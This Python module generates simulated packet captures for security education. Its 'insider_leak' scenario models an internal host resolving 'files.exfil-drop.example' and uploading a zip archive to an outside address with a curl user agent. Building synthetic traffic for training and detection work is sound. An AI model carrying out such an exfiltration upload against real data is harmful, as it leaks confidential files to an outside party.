"""Deterministic scenario PCAPs (education data, flagged as simulated)."""
from .. import network as n


def insider_leak(path):
    t = 1735779600  # 2025-01-02T01:00:00Z
    pk = [(t, n._eth(n._udp("10.20.0.15", "10.20.0.1", 53001, 53, n.dns_query("intranet.corp.example", 1))))]
    pk += n.http_session(t + 30, "10.20.0.15", "10.20.0.80", 49100, "intranet.corp.example", "/wiki/weekly",
                         b"weekly notes")
    pk += [(t + 600, n._eth(n._udp("10.20.0.15", "10.20.0.1", 53002, 53, n.dns_query("files.exfil-drop.example", 2))))]
    pk += n.http_session(t + 601, "10.20.0.15", "203.0.113.9", 49200, "files.exfil-drop.example",
                         "/upload/design.zip", b"PK\x03\x04" + b"\0" * 64, ua="curl/7.81.0")
    n.write_pcap(path, pk)


PCAPS = {"insider-leak": insider_leak}
